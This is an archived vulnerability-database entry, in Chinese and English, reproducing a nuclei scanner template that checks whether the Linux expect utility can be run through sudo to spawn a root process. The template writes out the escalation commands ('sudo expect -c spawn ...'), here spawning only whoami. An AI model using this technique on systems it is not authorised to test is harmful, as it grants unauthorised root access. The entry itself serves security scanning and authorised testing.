---
title: 'privesc-expect: expect - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: expect
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-expect.yaml
biupoc_url: https://poc.biu.life/ti/wFqjFZFCAOMx74ioivOhNXW4onkWwDsG0h8DwIOCQ4irBySKR013TqoDTROWpbT1RhyQ2EvPbsbhpvnmz1mF
references:
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-expect.yaml
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/tranquac/Linux-Privilege-Escalation
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://github.com/m0nad/awesome-privilege-escalation
- https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux
- https://github.com/pentestmonkey/unix-privesc-check
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
---

# privesc-expect: expect - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wFqjFZFCAOMx74ioivOhNXW4onkWwDsG0h8DwIOCQ4irBySKR013TqoDTROWpbT1RhyQ2EvPbsbhpvnmz1mF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：expect
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

expect is a Unix scripting and testing utility that automates interactive applications such as telnet, ftp, passwd, fsck, rlogin, tip, and more. It uses scripts to control interactive applications, making it useful for automating tasks that involve user input.

## PoC

```yaml
id: privesc-expect

info:
  name: expect - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    expect is a Unix scripting and testing utility that automates interactive applications such as telnet, ftp, passwd, fsck, rlogin, tip, and more. It uses scripts to control interactive applications, making it useful for automating tasks that involve user input.
  reference:
    - https://gtfobins.github.io/gtfobins/expect/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,expect,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      expect -c 'spawn whoami;interact'

  - engine:
      - sh
      - bash
    source: |
      sudo expect -c 'spawn whoami;interact'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a004730450221009f2596492cad6fcd37c1bda2fc8a14a9af44ec2f0177d5df7eac23a322c04bc7022001fdc068baee73c38fcdc9f126f2b9ad1b5c84b76d7b3fbaa2863802a31aa7a8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-expect-expect-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-expect-expect-privilege-escalation.yaml)


## 参考链接

- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-expect.yaml
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/tranquac/Linux-Privilege-Escalation
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://github.com/m0nad/awesome-privilege-escalation
- https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux
- https://github.com/pentestmonkey/unix-privesc-check
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
